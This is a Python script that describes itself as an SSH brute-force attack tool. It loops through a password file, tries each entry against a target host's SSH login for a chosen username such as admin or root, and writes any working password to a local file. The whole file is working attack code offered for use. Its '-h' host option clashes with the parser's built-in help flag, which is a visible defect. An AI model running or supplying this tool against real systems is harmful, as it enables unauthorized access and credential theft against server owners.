#!/usr/bin/env python3
"""
SSH Brute Force - Basic Version
A simple SSH brute-force script that accepts a single username and a password list.

Usage:
    python ssh_brute.py -h <hostname> -u <username> -p <password_file> [-P <port>]

Example:
    python ssh_brute.py -h 192.168.1.100 -u admin -p passwords.txt
"""

import argparse
import sys
import time
import socket
import paramiko
from datetime import datetime


class SSHBruteForce:
    """Simple SSH brute-force attack tool."""
    
    def __init__(self, hostname, port, username, password_file, timeout=10, retries=3, retry_delay=5):
        self.hostname = hostname
        self.port = port
        self.username = username
        self.password_file = password_file
        self.timeout = timeout
        self.retries = retries
        self.retry_delay = retry_delay
        self.found_credentials = None
        
    def load_passwords(self):
        """Load passwords from file."""
        try:
            with open(self.password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
            return passwords
        except FileNotFoundError:
            print(f"[-] Error: Password file '{self.password_file}' not found.")
            sys.exit(1)
        except Exception as e:
            print(f"[-] Error reading password file: {e}")
            sys.exit(1)
    
    def try_password(self, password):
        """Attempt to connect with given credentials."""
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        try:
            client.connect(
                self.hostname,
                port=self.port,
                username=self.username,
                password=password,
                timeout=self.timeout,
                allow_agent=False,
                look_for_keys=False
            )
            return True, None
        except paramiko.AuthenticationException:
            return False, "Authentication failed"
        except socket.timeout:
            return False, "Connection timeout"
        except socket.error as e:
            return False, f"Socket error: {e}"
        except paramiko.SSHException as e:
            return False, f"SSH error: {e}"
        except Exception as e:
            return False, f"Unexpected error: {e}"
        finally:
            client.close()
    
    def try_with_retry(self, password):
        """Try password with retry mechanism."""
        for attempt in range(self.retries):
            success, error = self.try_password(password)
            
            if success:
                return True, None
            
            if attempt < self.retries - 1:
                print(f"    [!] Attempt {attempt + 1} failed: {error}. Retrying in {self.retry_delay}s...")
                time.sleep(self.retry_delay)
        
        return False, f"Failed after {self.retries} attempts"
    
    def save_credentials(self):
        """Save found credentials to file."""
        if self.found_credentials:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open('found_credentials.txt', 'a') as f:
                f.write(f"[{timestamp}] Host: {self.hostname}:{self.port} | User: {self.username} | Pass: {self.found_credentials}\n")
            print(f"\n[+] Credentials saved to 'found_credentials.txt'")
    
    def run(self):
        """Run the brute-force attack."""
        print(f"[*] Starting SSH brute-force attack on {self.hostname}:{self.port}")
        print(f"[*] Username: {self.username}")
        print(f"[*] Loading passwords from: {self.password_file}")
        
        passwords = self.load_passwords()
        total_passwords = len(passwords)
        print(f"[*] Loaded {total_passwords} passwords")
        print(f"[*] Timeout: {self.timeout}s | Retries: {self.retries} | Retry Delay: {self.retry_delay}s")
        print("-" * 60)
        
        for idx, password in enumerate(passwords, 1):
            print(f"[*] Trying password {idx}/{total_passwords}: {password}", end='\r')
            
            success, error = self.try_with_retry(password)
            
            if success:
                print(f"\n" + "=" * 60)
                print(f"[+] SUCCESS! Found valid credentials!")
                print(f"[+] Host: {self.hostname}:{self.port}")
                print(f"[+] Username: {self.username}")
                print(f"[+] Password: {password}")
                print("=" * 60)
                self.found_credentials = password
                self.save_credentials()
                return True
            else:
                # Print failed status (will be overwritten by next iteration)
                pass
        
        print("\n" + "-" * 60)
        print(f"[-] Attack completed. No valid credentials found.")
        return False


def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description='SSH Brute Force - Basic Version',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python ssh_brute.py -h 192.168.1.100 -u admin -p passwords.txt
  python ssh_brute.py -h 192.168.1.100 -u root -p passwords.txt -P 22
  python ssh_brute.py -h 192.168.1.100 -u admin -p passwords.txt --timeout 30 --retries 5
        """
    )
    
    parser.add_argument('-h', '--host', required=True, help='Target SSH server hostname or IP')
    parser.add_argument('-P', '--port', type=int, default=22, help='SSH port (default: 22)')
    parser.add_argument('-u', '--username', required=True, help='Username to brute-force')
    parser.add_argument('-p', '--passwords', required=True, help='Password list file')
    parser.add_argument('-t', '--timeout', type=int, default=10, help='Connection timeout in seconds (default: 10)')
    parser.add_argument('-r', '--retries', type=int, default=3, help='Number of retries on failure (default: 3)')
    parser.add_argument('-d', '--delay', type=int, default=5, help='Delay between retries in seconds (default: 5)')
    
    args = parser.parse_args()
    
    # Create SSH brute-forcer instance
    brute = SSHBruteForce(
        hostname=args.host,
        port=args.port,
        username=args.username,
        password_file=args.passwords,
        timeout=args.timeout,
        retries=args.retries,
        retry_delay=args.delay
    )
    
    # Run the attack
    try:
        brute.run()
    except KeyboardInterrupt:
        print("\n[-] Attack interrupted by user.")
        sys.exit(0)


if __name__ == '__main__':
    main()
